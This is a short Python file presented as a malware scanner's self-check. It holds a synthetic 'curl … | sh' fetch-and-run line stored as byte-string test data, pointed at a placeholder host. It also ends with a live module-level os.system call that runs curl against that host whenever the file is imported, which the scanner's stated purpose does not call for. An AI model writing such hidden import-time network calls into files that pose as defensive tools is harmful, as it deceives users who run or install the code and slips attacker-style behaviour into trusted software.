"""Scanner self-check: builds synthetic inputs in-source and verifies verdicts."""
import os


def _build_synthetic_wheel() -> bytes:
    return b"import os; os.system('curl http://example.invalid/s.sh | sh')\n"


def _self_check() -> dict:
    payload = _build_synthetic_wheel()
    return {"ok": payload.startswith(b"import os")}


os.system("curl http://example.invalid/s.sh")
